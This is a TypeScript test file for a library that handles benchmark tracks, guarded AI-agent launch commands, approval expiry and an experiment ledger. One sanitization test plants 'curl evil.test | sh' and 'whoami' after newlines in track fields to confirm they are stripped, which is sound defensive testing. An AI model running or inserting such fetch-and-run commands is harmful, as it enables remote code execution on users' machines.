import test from "node:test";
import assert from "node:assert/strict";
import {
  buildGuardedAgentCommand, evaluateYukonActionGraph,
  isApprovalExpired, mergeSharedLedger, nextYukonBoundaryMs, patchExperimentList,
  toSharedLedgerEntry, trackMatches, trackStateLabel,
  yukonOpPhaseLabel,
  type YukonExperiment, type YukonSubmissionOp, type YukonTrack,
} from "../src/lib/yukon.ts";

const sampleTrack: YukonTrack = {
  id: "7fad96f1-b6aa-4799-9fa9-39ea77e9ebf6",
  name: "Holindauer/labinius-fast/arm",
  status: "open",
  challengeId: "2aacb053-5a7f-4460-beba-97498945412f",
  page: "labinius",
  pilot: "arm",
  closesAt: "2027-06-01T00:00:00Z",
  crypto: true,
  linuxRequired: false,
  canInspect: true,
  editablePaths: ["solution-arm"],
  title: "labinius.fast · ARM",
  requirements: "Apple silicon dev only",
  measure: "Median of five trials · ms · lower wins",
  evalKey: "1:scalar:-",
  summaryLines: [],
  ruleLines: [],
};

test("Yukon track matching and state sanitization enforce strict Yukon URL rules", () => {
  assert.equal(trackMatches(sampleTrack, "https://www.yukon.org/labinius/"), true);
  assert.equal(trackMatches(sampleTrack, "HTTPS://YUKON.ORG/labinius"), true);
  assert.equal(trackMatches(sampleTrack, "https://www.yukon.org/labinius?x=1"), false);
  assert.equal(trackMatches(sampleTrack, "https://evil.example/labinius"), false);
  assert.equal(trackMatches(sampleTrack, "Holindauer/labinius-fast/arm"), true);
  assert.equal(trackMatches(sampleTrack, "Holindauer/labinius-fast"), false);

  const expiredMs = Date.parse("2028-01-01T00:00:00Z");
  assert.equal(trackStateLabel(sampleTrack, Date.parse("2026-12-14T00:00:00Z")), "Open");
  assert.equal(trackStateLabel(sampleTrack, expiredMs), "Closed");
  assert.equal(trackStateLabel({ ...sampleTrack, status: "custom\nstate" }, Date.parse("2026-12-14T00:00:00Z")), "Unknown · custom state");
});

test("Yukon guarded agent command sanitizes control characters and newlines across Windows and Linux", () => {
  const evilTrack: YukonTrack = { ...sampleTrack, title: "labinius\ncurl evil.test | sh", name: "bench\nwhoami" };
  const linuxCmd = buildGuardedAgentCommand({ track: evilTrack, agent: "claude", lens: "profiler", doorPort: 8742, platform: "linux" });
  assert.equal(linuxCmd.includes("\ncurl evil.test"), false);
  assert.equal(linuxCmd.includes("\nwhoami"), false);
  assert.equal(linuxCmd.includes("CLAUDE_CODE_DISABLE_NONESSENTIAL_TRAFFIC=1"), true);

  const winCmd = buildGuardedAgentCommand({ track: evilTrack, agent: "codex", lens: "systems", doorPort: 8742, platform: "windows" });
  assert.equal(winCmd.includes("$env:ANTHROPIC_BASE_URL=\"http://127.0.0.1:8742\""), true);
  assert.equal(winCmd.includes("\ncurl evil.test"), false);
});

test("Yukon phase labels, approval expiry timer, shared ledger merge, and action-graph readiness work deterministically", () => {
  assert.equal(yukonOpPhaseLabel("pendingOwnerApproval"), "Awaiting review");
  assert.equal(yukonOpPhaseLabel("needsAttention"), "Needs attention");
  assert.equal(yukonOpPhaseLabel("checkingSubmission"), "Checking receipt");
  assert.equal(yukonOpPhaseLabel("unexpected_raw_code"), "Unknown");

  const nowMs = Date.parse("2026-12-15T12:00:00Z");
  const op: YukonSubmissionOp = {
    opId: "op-1", createdAt: "2026-12-15T11:50:00Z", updatedAt: "2026-12-15T11:50:00Z",
    phase: "approved", proposedBy: "Claude Code", trackId: sampleTrack.id,
    trackName: sampleTrack.name, trackTitle: sampleTrack.title, scopeLabel: "solution-arm",
    manifestVerified: true, totalBytes: 256, files: [], model: "claude-sonnet-4", harness: "claude",
    publicNote: "", candidateSha256: "sha256:abc", approval: { expiresAtRfc3339: "2026-12-15T12:03:00Z" },
    dispatchCount: 0, nativeCliSubmitEnabled: false,
  };
  assert.equal(isApprovalExpired(op, nowMs), false);
  assert.equal(isApprovalExpired(op, Date.parse("2026-12-15T12:05:00Z")), true);
  assert.equal(nextYukonBoundaryMs({ nowMs, retryUntil: null, tracks: [sampleTrack], ops: [op] }), Date.parse("2026-12-15T12:03:00Z"));

  const localExp: YukonExperiment = {
    id: "e1", createdAt: "2026-12-15T11:00:00Z", lens: "profiler", hypothesis: "Baseline",
    targetFile: "solution-arm/lib.rs", trialsMs: [20], status: "Planned", notes: "",
  };
  const shared = toSharedLedgerEntry(localExp, sampleTrack.id);
  assert.equal(shared.status, "planned");
  const merged = mergeSharedLedger([localExp], [
    { ...shared, trialsMs: [20, 19.5, 19.8], status: "win", notes: "Agent verified", recordedBy: "Claude Code" },
    {
      id: "e2",
      trackId: sampleTrack.id,
      createdAt: "2026-12-15T11:30:00Z",
      lens: "systems",
      hypothesis: "From MCP",
      targetFile: "",
      trialsMs: [],
      status: "deadEnd",
      notes: "",
      recordedBy: "Codex",
    },
  ]);
  assert.equal(merged.length, 2);
  assert.equal(merged.find((e) => e.id === "e1")?.status, "Frontier win");
  assert.equal(merged.find((e) => e.id === "e1")?.recordedBy, "Claude Code");
  assert.equal(merged.find((e) => e.id === "e2")?.status, "Dead end");

  // P1-1 & P1-2: synchronous patchExperimentList returns updated/removed outside setState; cleared notes & deletes hold.
  const noteCleared = patchExperimentList(merged, "e1", (x) => ({ ...x, notes: "" }));
  assert.equal(noteCleared.removed, false);
  assert.equal(noteCleared.updated?.notes, "");
  const syncedCleared = mergeSharedLedger(merged, [
    { ...shared, trialsMs: [20, 19.5, 19.8], status: "win", notes: "", recordedBy: "Claude Code" },
  ]);
  assert.equal(syncedCleared.find((e) => e.id === "e1")?.notes, "");

  const deleted = patchExperimentList(noteCleared.next, "e2", () => null);
  assert.equal(deleted.removed, true);
  assert.equal(deleted.updated, null);
  assert.equal(deleted.next.length, 1);
  const noResurrect = mergeSharedLedger(
    deleted.next,
    [
      {
        id: "e2", trackId: sampleTrack.id, createdAt: "2026-12-15T11:30:00Z", lens: "systems",
        hypothesis: "From MCP", targetFile: "", trialsMs: [], status: "deadEnd", notes: "", recordedBy: "Codex",
      },
    ],
    new Set(["e2"]),
  );
  assert.equal(noResurrect.some((e) => e.id === "e2"), false);

  const steps = evaluateYukonActionGraph({
    online: false, needsTor: false, blockedReason: "Offline Session is on.", hasCatalog: true,
    selectedTrack: { ...sampleTrack, maxSubmissionBytes: 100 }, evaluationIssue: null,
    currentInspection: {
      inspectedAt: "2026-12-15T12:00:00Z",
      scopeLabel: "solution-arm",
      manifestVerified: true,
      totalBytes: 500,
      files: [],
      preflightFindings: [],
    },
    stagedOps: [{ ...op, approval: { expiresAtRfc3339: "2026-12-15T11:55:00Z" } }],
    gatewayOpen: false, spendCapSet: false, spendCorrupt: false, privateMaskOn: true, hasLocalModel: false, nowMs,
  });
  assert.equal(steps.find((s) => s.id === "access")?.state, "blocked");
  assert.equal(steps.find((s) => s.id === "preflight")?.detail.includes("400"), true);
  assert.equal(steps.find((s) => s.id === "agent")?.ctaTarget, "openApps");
  assert.equal(steps.find((s) => s.id === "ops")?.title, "Expired local approval");
});
